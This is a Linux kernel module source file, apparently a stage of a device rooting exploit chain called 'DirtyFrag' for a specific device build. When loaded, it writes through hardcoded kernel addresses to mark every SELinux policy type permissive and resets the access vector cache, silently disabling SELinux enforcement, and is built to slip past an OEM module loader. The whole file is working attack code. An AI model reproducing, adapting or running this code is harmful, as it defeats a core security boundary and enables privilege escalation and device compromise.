// SPDX-License-Identifier: GPL-2.0
/* df_self_v4b (GXDH carrier stager): SELinux permissive switch via
 * policydb.permissive_map. Import-free build (no printk/pr_err) for the
 * GXDH OEM module loader; always returns 0 and stays loaded.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/types.h>
#include <linux/errno.h>

/* GXDH (KASLR off, verified: no /chosen/kaslr-seed) */
#define A_SELINUX_STATE   0xffffffc011f68518UL
#define A_AVC_SS_RESET    0xffffffc0106946d8UL
#define A_EBITMAP_SET_BIT 0xffffffc0106a6f00UL

#include "include/security.h"
#include "ss/policydb.h"
#include "ss/services.h"

#define PERMISSIVE_TYPES_MAX 8192

static __nocfi void set_permissive_all(void)
{
	struct selinux_state *st = (struct selinux_state *)A_SELINUX_STATE;
	int (*set_bit)(struct ebitmap *, unsigned long, int) =
		(void *)A_EBITMAP_SET_BIT;
	void (*avc_reset)(struct selinux_avc *, u32) =
		(void *)A_AVC_SS_RESET;
	struct policydb *db;
	int i;

	if (offsetof(struct selinux_state, avc) != 16 ||
	    offsetof(struct selinux_state, ss) != 24)
		return;
	if (!st->ss)
		return;

	db = &st->ss->policydb;
	for (i = 0; i < PERMISSIVE_TYPES_MAX; i++)
		set_bit(&db->permissive_map, (unsigned long)i, 1);
	if (st->avc)
		avc_reset(st->avc, 0);
}

static int __init v4b_init(void)
{
	set_permissive_all();
	return 0;
}

static void __exit v4b_exit(void)
{
}

module_init(v4b_init);
module_exit(v4b_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("dfroot-s21 GXDH port");
MODULE_DESCRIPTION("DirtyFrag GXDH carrier stager: SELinux permissive via policydb permissive_map");
